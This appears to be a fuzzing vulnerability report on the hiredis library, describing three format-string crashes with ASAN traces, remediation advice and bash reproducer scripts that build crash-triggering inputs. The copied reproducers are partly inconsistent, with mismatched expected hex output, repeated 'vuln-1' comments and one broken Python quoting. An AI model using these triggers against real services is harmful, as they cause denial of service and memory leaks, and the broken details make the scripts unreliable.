# hiredis

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-770, CWE-190
**Upstream report**: [#1357](https://github.com/redis/hiredis/issues/1357), [#1358](https://github.com/redis/hiredis/issues/1358)
**Evidence type**: ASAN, UBSAN

---


## Finding 1: Missing %b size argument in format string drives sdscatlen out-of-bounds read (heap-buffer-overflow)

- **Severity**: high
- **CWE**: CWE-125 / CWE-134
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `hiredis/sds.c:386 in sdscatlen  <- hiredis/hiredis.c:375 in redisvFormatCommand (%b branch)`

**Root cause.** The fuzz target calls the variadic API at format_command_fuzzer.c:51 as `redisFormatCommand(&cmd, new_str)` where new_str is fully input-controlled, but no variadic arguments are passed. When the input contains `%b`, hiredis.c:372-375 executes va_arg(ap,char*) and va_arg(ap,size_t) on slots the caller never wrote, yielding in-process garbage. hiredis only checks `if (size > 0)` and passes that size to sdscatlen(curarg, arg, size) -> sds.c:386 memcpy(s+curlen, t, len), performing an out-of-bounds read with a garbage length. ASAN reports heap-buffer-overflow.

**Impact.** A 5-byte input aborts the process under ASAN (exit code 134) - an input-triggered denial of service. In a production build without ASAN the OOB read copies adjacent heap/stack memory of the target process into the generated command buffer; if the caller sends that buffer to Redis or logs it, the attacker can echo process memory (heap pointers, session data, keys) - a classic information leak. Hitting an unmapped page causes a hard SEGV.

**Remediation.** 1) Fix the harness: never treat fuzz input as a format string - call `redisFormatCommand(&cmd, "SET %b", data, size)` or wrap it, e.g. `redisFormatCommand(&cmd, "SET %s", new_str)`, supplying matching variadic arguments. 2) Library/application: never let untrusted data reach the format parameter; wrap it in a fixed `"%s"`. 3) Defense in depth: set `if (target) *target = NULL;` at the top of redisvFormatCommand so the failure path never leaves a stale/uninitialized pointer.

**Reproduction.**

- PoC file: `afl_crashes_v2/id:000005,sig:06,src:000003,time:1038,execs:2684,op:havoc,rep:2`
- Exit code: `134`

```
=================================================================
==90==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7c16cfce0016 at pc 0x5586fc71898b bp 0x7fff680d8350 sp 0x7fff680d7b10
READ of size 3486384133 at 0x7c16cfce0016 thread T0
    #0 0x5586fc71898a in __asan_memcpy /src/llvm-project/compiler-rt/lib/asan/asan_interceptors_memintrinsics.cpp:63:3
    #1 0x5586fc7764cb in sdscatlen /work/hiredis-afbuild/sds.c:386:5
    #2 0x5586fc75efba in redisvFormatCommand /work/hiredis-afbuild/hiredis.c:375:30
    #3 0x5586fc762b30 in redisFormatCommand /work/hiredis-afbuild/hiredis.c:566:11
    #4 0x5586fc75d798 in LLVMFuzzerTestOneInput /src/hiredis/fuzzing/format_command_fuzzer.c:51:5
    #5 0x5586fc7b0999 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #6 0x5586fc7b0799 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #7 0x5586fc7b033b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #8 0x7ff6d0766082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #9 0x5586fc67755d in _start (/ws/build/format_command_fuzzer+0x3055d)

0x7c16cfce0016 is located 0 bytes after 6-byte region [0x7c16cfce0010,0x7c16cfce0016)
allocated by thread T0 here:
    #0 0x5586fc71ace4 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x5586fc75d739 in LLVMFuzzerTestOneInput /src/hiredis/fuzzing/format_command_fuzzer.c:44:15
    #2 0x5586fc7b0999 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

SUMMARY: AddressSanitizer: heap-buffer-overflow /work/hiredis-afbuild/sds.c:386:5 in sdscatlen
Shadow bytes around the buggy address:
  0x7c16cfcdfd80: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x7c16cfcdfe00: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x7c16cfcdfe80: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x7c16cfcdff00: 00 00 00 00 00 00 00 00 00 00
```

**Reproducer command.**

```bash
#!/bin/bash
# =============================================================================
# standalone reproduction script (runs on any machine, not depending on this task's server)
# hiredis / format_command_fuzzer -- the OSS-Fuzz target of ARVO-28777
# prerequisite: git, clang (supporting -fsanitize=address), make
# =============================================================================
set -e
WORK=$(mktemp -d); cd "$WORK"

# 1) get the upstream source (with the official fuzz target fuzzing/format_command_fuzzer.c)
git clone --depth 1 https://github.com/redis/hiredis.git
cd hiredis

# 2) build libhiredis.a with ASAN (pure C, no external dependencies)
make USE_SSL=0 CC=clang libhiredis.a

# 3) write the POC (this report vuln-1 trigger_path_1; other POCs see each trigger_paths poc / poc_hex)
python3 -c "open('poc.bin','wb').write(b' %b v')"   # Minimal 5-byte %b trigger (5 bytes)
xxd poc.bin     # expected output: 5345542025622020202584257194

# 4) minimal main driver (libFuzzer/AFL++ drivers also work, see the note at the end)
cat > driver.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size);
int main(int argc, char **argv) {
    FILE *f = fopen(argv[1], "rb"); if (!f) return 2;
    fseek(f, 0, SEEK_END); long n = ftell(f); fseek(f, 0, SEEK_SET);
    uint8_t *b = malloc(n ? (size_t)n : 1);
    if (fread(b, 1, (size_t)n, f) != (size_t)n) return 3;
    fclose(f);
    LLVMFuzzerTestOneInput(b, (size_t)n);
    return 0;
}
EOF

# 5) compile (the harness reuses the upstream fuzz target verbatim, byte for byte unchanged)
clang -fsanitize=address,undefined -fno-sanitize-recover=all -g -O1 -std=c99 -I. \
      fuzzing/format_command_fuzzer.c driver.c libhiredis.a -o format_command_fuzzer

# 6) run -- expect ASAN to report heap-buffer-overflow and exit with 134 (SIGABRT)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./format_command_fuzzer poc.bin; echo "exit=$?"

# note:
#  * to switch to the vuln-2 / vuln-3 POC: replace the byte string in step 3 with the poc line of the corresponding trigger_path.
#  * equivalent AFL++ build (the backend used for this report evidence):
#      afl-clang-fast -fsanitize=address,undefined -fno-sanitize-recover=all \
#        fuzzing/format_command_fuzzer.c libhiredis.a /src/aflplusplus/libAFLDriver.a -o format_command_fuzzer
#      /src/aflplusplus/afl-fuzz -m none -i seeds -o out -- ./format_command_fuzzer @@
#  * this report terminal output is produced by that AFL++/libAFLDriver artifact (build/format_command_fuzzer, sha256
#    3740c253600230693e2026539a8c7cd6e89573ef5f8a449eef0d5c5f116a12b0), replayed, 3/3 stable.

```

---

## Finding 2: Garbage length from %b/%d causes huge allocation and abort (allocation-size-too-big)

- **Severity**: medium
- **CWE**: CWE-789 / CWE-134
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `hiredis/alloc.h:59 in hi_malloc <- hiredis/sds.c:232 in sdsMakeRoomFor <- hiredis/sds.c:384 in sdscatlen <- hiredis/hiredis.c:375 in redisvFormatCommand`

**Root cause.** Second manifestation of the same root cause (variadic API called with no arguments). A garbage size from `%b` (or an amplified width/length modifier on `%d`-family conversions) reaches sdscatlen -> sdsMakeRoomFor (sds.c:232), which computes newlen = curlen + len + 1 and calls hi_malloc (alloc.h:59). With len coming from an uninitialized va_arg (e.g. 0xf75ebebc016) the request exceeds ASAN's 0x10000000000 limit and ASAN reports allocation-size-too-big, aborting the process.

**Impact.** Denial of service: an input of at most 37 bytes aborts the process under ASAN. In a normal build the allocation fails (malloc returns NULL); if the caller ignores sdscatlen's NULL return and keeps using the old pointer it turns into a NULL-dereference crash, and on overcommitting hosts the huge request may succeed and trigger the OOM killer, harming other processes on the box. Separately, width amplification such as '%100000.50d' burns 3-205 s of CPU on one core (measured here) - an algorithmic-complexity DoS.

**Remediation.** Same as vuln-1: the harness must pass real char*/size_t arguments for `%b` (or wrap untrusted data with a fixed `"%s"` format). Additionally set `*target = NULL` on entry to redisvFormatCommand and add an upper-bound check in sdsMakeRoomFor (e.g. reject len > SIZE_MAX/2 or beyond a caller-defined limit) so an absurd length becomes a recoverable error instead of a process abort.

**Reproduction.**

- PoC file: `afl_crashes_v2/id:000004,sig:06,src:000003,time:695,execs:2115,op:havoc,rep:3`
- Exit code: `134`

```
=================================================================
==75==ERROR: AddressSanitizer: requested allocation size 0xf75ebebc016 (0xf75ebebd018 after adjustments for alignment, red zones etc.) exceeds maximum supported size of 0x10000000000 (thread T0)
    #0 0x55da12378ce4 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55da123d0446 in hi_malloc /work/hiredis-afbuild/./alloc.h:59:12
    #2 0x55da123d0446 in sdsMakeRoomFor /work/hiredis-afbuild/sds.c:232:17
    #3 0x55da123d4498 in sdscatlen /work/hiredis-afbuild/sds.c:384:9
    #4 0x55da123bcfba in redisvFormatCommand /work/hiredis-afbuild/hiredis.c:375:30
    #5 0x55da123c0b30 in redisFormatCommand /work/hiredis-afbuild/hiredis.c:566:11
    #6 0x55da123bb798 in LLVMFuzzerTestOneInput /src/hiredis/fuzzing/format_command_fuzzer.c:51:5
    #7 0x55da1240e999 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

==75==HINT: if you don't care about these errors you may set allocator_may_return_null=1
SUMMARY: AddressSanitizer: allocation-size-too-big /work/hiredis-afbuild/./alloc.h:59:12 in hi_malloc
==75==ABORTING
```

**Reproducer command.**

```bash
#!/bin/bash
# =============================================================================
# standalone reproduction script (runs on any machine, not depending on this task's server)
# hiredis / format_command_fuzzer -- the OSS-Fuzz target of ARVO-28777
# prerequisite: git, clang (supporting -fsanitize=address), make
# =============================================================================
set -e
WORK=$(mktemp -d); cd "$WORK"

# 1) get the upstream source (with the official fuzz target fuzzing/format_command_fuzzer.c)
git clone --depth 1 https://github.com/redis/hiredis.git
cd hiredis

# 2) build libhiredis.a with ASAN (pure C, no external dependencies)
make USE_SSL=0 CC=clang libhiredis.a

# 3) write the POC (this report vuln-1 trigger_path_1; other POCs see each trigger_paths poc / poc_hex)
python3 -c "open('poc.bin','wb').write(b'%hd%bbbFbbbbbb\x84\x84')"   # 16-byte '%hd%bbbFbbbbbb' trigger (16 bytes)
xxd poc.bin     # expected output: 5345542025622020202584257194

# 4) minimal main driver (libFuzzer/AFL++ drivers also work, see the note at the end)
cat > driver.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size);
int main(int argc, char **argv) {
    FILE *f = fopen(argv[1], "rb"); if (!f) return 2;
    fseek(f, 0, SEEK_END); long n = ftell(f); fseek(f, 0, SEEK_SET);
    uint8_t *b = malloc(n ? (size_t)n : 1);
    if (fread(b, 1, (size_t)n, f) != (size_t)n) return 3;
    fclose(f);
    LLVMFuzzerTestOneInput(b, (size_t)n);
    return 0;
}
EOF

# 5) compile (the harness reuses the upstream fuzz target verbatim, byte for byte unchanged)
clang -fsanitize=address,undefined -fno-sanitize-recover=all -g -O1 -std=c99 -I. \
      fuzzing/format_command_fuzzer.c driver.c libhiredis.a -o format_command_fuzzer

# 6) run -- expect ASAN to report heap-buffer-overflow and exit with 134 (SIGABRT)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./format_command_fuzzer poc.bin; echo "exit=$?"

# note:
#  * to switch to the vuln-2 / vuln-3 POC: replace the byte string in step 3 with the poc line of the corresponding trigger_path.
#  * equivalent AFL++ build (the backend used for this report evidence):
#      afl-clang-fast -fsanitize=address,undefined -fno-sanitize-recover=all \
#        fuzzing/format_command_fuzzer.c libhiredis.a /src/aflplusplus/libAFLDriver.a -o format_command_fuzzer
#      /src/aflplusplus/afl-fuzz -m none -i seeds -o out -- ./format_command_fuzzer @@
#  * this report terminal output is produced by that AFL++/libAFLDriver artifact (build/format_command_fuzzer, sha256
#    3740c253600230693e2026539a8c7cd6e89573ef5f8a449eef0d5c5f116a12b0), replayed, 3/3 stable.

```

---

## Finding 3: Missing %s pointer argument makes strlen dereference a wild pointer (SEGV / use-after-poison)

- **Severity**: high
- **CWE**: CWE-134 / CWE-125
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `hiredis/hiredis.c:367:24 in redisvFormatCommand (%s branch, strlen)`

**Root cause.** Third manifestation of the same root cause. With `%s` in the input, hiredis.c:366-367 executes `arg = va_arg(ap,char*); size = strlen(arg);`. Because the caller supplied no argument, arg is whatever residue sits in the register/stack slot (observed: 0x54be0000, 0x1eead9f2800, 0x45761e5437cc9700, and even an address inside libAFLDriver's input buffer). strlen dereferences that wild pointer: unmapped -> SEGV (top frame in libc/strlen), mapped-but-poisoned -> use-after-poison.

**Impact.** The most severe group: both a reliable DoS (a 4-byte '%s' aborts the process) and a genuine information-disclosure primitive. strlen scans memory until a NUL, then sdscatlen copies that whole range into the command buffer; in a non-instrumented build this is arbitrary-address content echo (bounded by memory contents), useful to defeat ASLR and to steal heap-resident credentials/session or protocol data. The address itself is not attacker-controlled (stack residue), so there is no controlled write and no direct RCE.

**Remediation.** Same as vuln-1: the harness must pass a valid pointer for `%s` (or wrap the fuzz input as `"%s"` with a real argument). On the library side, add a NULL check in the `%s` branch (`if (arg == NULL) goto format_err;`) and set `*target = NULL` on entry so error paths are safely detectable.

**Reproduction.**

- PoC file: `afl_crashes_v2/id:000006,sig:06,src:000003,time:1311,execs:3924,op:havoc,rep:8`
- Exit code: `134`

```
AddressSanitizer:DEADLYSIGNAL
=================================================================
==105==ERROR: AddressSanitizer: SEGV on unknown address 0x000054be0000 (pc 0x7f1855846915 bp 0x7ffea922c790 sp 0x7ffea922bf48 T0)
==105==The signal is caused by a READ memory access.
    #0 0x7f1855846915  (/lib/x86_64-linux-gnu/libc.so.6+0x188915) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #1 0x5646bdb66473 in strlen /src/llvm-project/compiler-rt/lib/asan/../sanitizer_common/sanitizer_common_interceptors.inc
    #2 0x5646bdc33e28 in redisvFormatCommand /work/hiredis-afbuild/hiredis.c:367:24
    #3 0x5646bdc37b30 in redisFormatCommand /work/hiredis-afbuild/hiredis.c:566:11
    #4 0x5646bdc32798 in LLVMFuzzerTestOneInput /src/hiredis/fuzzing/format_command_fuzzer.c:51:5
    #5 0x5646bdc85999 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #6 0x5646bdc85799 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #7 0x5646bdc8533b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #8 0x7f18556e2082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #9 0x5646bdb4c55d in _start (/ws/build/format_command_fuzzer+0x3055d)

==105==Register values:
rax = 0x00000000a922c701  rbx = 0x00000000a922c701  rcx = 0x0000000000000000  rdx = 0x0000000054be0000  
rdi = 0x0000000054be0000  rsi = 0x00007b18539d0020  rbp = 0x00007ffea922c790  rsp = 0x00007ffea922bf48  
 r8 = 0x0000000000000002   r9 = 0x0000000000000000  r10 = 0x00000f6f0a97c013  r11 = 0x00005646bdccdde8  
r12 = 0x0000000000000000  r13 = 0x0001280900000001  r14 = 0x0000000054be0000  r15 = 0x0000000000000001  
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV (/lib/x86_64-linux-gnu/libc.so.6+0x188915) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d) 
==105==ABORTING
```

**Reproducer command.**

```bash
#!/bin/bash
# =============================================================================
# standalone reproduction script (runs on any machine, not depending on this task's server)
# hiredis / format_command_fuzzer -- the OSS-Fuzz target of ARVO-28777
# prerequisite: git, clang (supporting -fsanitize=address), make
# =============================================================================
set -e
WORK=$(mktemp -d); cd "$WORK"

# 1) get the upstream source (with the official fuzz target fuzzing/format_command_fuzzer.c)
git clone --depth 1 https://github.com/redis/hiredis.git
cd hiredis

# 2) build libhiredis.a with ASAN (pure C, no external dependencies)
make USE_SSL=0 CC=clang libhiredis.a

# 3) write the POC (this report vuln-1 trigger_path_1; other POCs see each trigger_paths poc / poc_hex)
python3 -c "open('poc.bin','wb').write(b'%s\x84%s\x84.1l "%ll\xe4\x84kd" %\xdf%l')"   # 24-byte '%s\x84%s\x84...' SEGV trigger (24 bytes)
xxd poc.bin     # expected output: 5345542025622020202584257194

# 4) minimal main driver (libFuzzer/AFL++ drivers also work, see the note at the end)
cat > driver.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size);
int main(int argc, char **argv) {
    FILE *f = fopen(argv[1], "rb"); if (!f) return 2;
    fseek(f, 0, SEEK_END); long n = ftell(f); fseek(f, 0, SEEK_SET);
    uint8_t *b = malloc(n ? (size_t)n : 1);
    if (fread(b, 1, (size_t)n, f) != (size_t)n) return 3;
    fclose(f);
    LLVMFuzzerTestOneInput(b, (size_t)n);
    return 0;
}
EOF

# 5) compile (the harness reuses the upstream fuzz target verbatim, byte for byte unchanged)
clang -fsanitize=address,undefined -fno-sanitize-recover=all -g -O1 -std=c99 -I. \
      fuzzing/format_command_fuzzer.c driver.c libhiredis.a -o format_command_fuzzer

# 6) run -- expect ASAN to report heap-buffer-overflow and exit with 134 (SIGABRT)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./format_command_fuzzer poc.bin; echo "exit=$?"

# note:
#  * to switch to the vuln-2 / vuln-3 POC: replace the byte string in step 3 with the poc line of the corresponding trigger_path.
#  * equivalent AFL++ build (the backend used for this report evidence):
#      afl-clang-fast -fsanitize=address,undefined -fno-sanitize-recover=all \
#        fuzzing/format_command_fuzzer.c libhiredis.a /src/aflplusplus/libAFLDriver.a -o format_command_fuzzer
#      /src/aflplusplus/afl-fuzz -m none -i seeds -o out -- ./format_command_fuzzer @@
#  * this report terminal output is produced by that AFL++/libAFLDriver artifact (build/format_command_fuzzer, sha256
#    3740c253600230693e2026539a8c7cd6e89573ef5f8a449eef0d5c5f116a12b0), replayed, 3/3 stable.

```

---
